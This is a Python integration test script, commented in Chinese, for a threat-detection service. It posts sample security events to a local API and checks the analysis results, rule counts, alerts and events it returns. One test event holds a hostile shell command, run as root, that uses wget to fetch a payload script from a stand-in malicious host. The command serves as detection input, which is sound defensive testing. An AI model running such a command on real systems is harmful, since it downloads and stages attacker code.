#!/usr/bin/env python
"""Test script for threat analysis integration"""
import requests
import json
import time
import sys

# 等待服务器准备好
time.sleep(2)

try:
    # 测试1: 创建一个包含shell命令的事件
    print("=== 测试1: Shell命令执行事件 ===")
    event1 = {
        "event_type": "shell_command",
        "hostname": "server-01",
        "process_name": "bash",
        "process_id": 1234,
        "command": "bash -c 'wget http://malicious.com/payload.sh'",
        "user": "root"
    }

    response = requests.post('http://127.0.0.1:8000/api/events/', json=event1, timeout=5)
    result = response.json()
    print(f"✓ 事件创建: {result['data']['event_id']}")
    
    analysis = result['data'].get('analysis', {})
    if isinstance(analysis, dict):
        print(f"✓ 分析状态: created={analysis.get('created')}")
        result_data = analysis.get('result', {})
        if isinstance(result_data, dict):
            print(f"✓ 场景: {result_data.get('scenario')}")
            print(f"✓ 严重程度: {result_data.get('severity')}")
            print(f"✓ 置信度: {result_data.get('confidence')}")
            print(f"✓ 匹配标签: {result_data.get('matched_labels')}")

    # 测试2: 查询规则概览
    print("\n=== 测试2: 规则概览 ===")
    response = requests.get('http://127.0.0.1:8000/api/rules/', timeout=5)
    rules = response.json()
    data = rules.get('data', {})
    print(f"✓ 标签数量: {data.get('label_count', 'N/A')}")
    print(f"✓ 转移规则数量: {data.get('transition_count', 'N/A')}")
    print(f"✓ 场景数量: {data.get('scenario_count', 'N/A')}")

    # 测试3: 查询告警
    print("\n=== 测试3: 告警查询 ===")
    response = requests.get('http://127.0.0.1:8000/api/alerts/', timeout=5)
    alerts = response.json()
    print(f"✓ 告警总数: {alerts['data']['total']}")

    # 测试4: 查询事件
    print("\n=== 测试4: 事件查询 ===")
    response = requests.get('http://127.0.0.1:8000/api/events/', timeout=5)
    events = response.json()
    print(f"✓ 事件总数: {events['data']['total']}")

    print("\n✅ 集成验证成功！所有API端点正常工作")
    sys.exit(0)

except Exception as e:
    print(f"\n❌ 测试失败: {e}")
    import traceback
    traceback.print_exc()
    sys.exit(1)
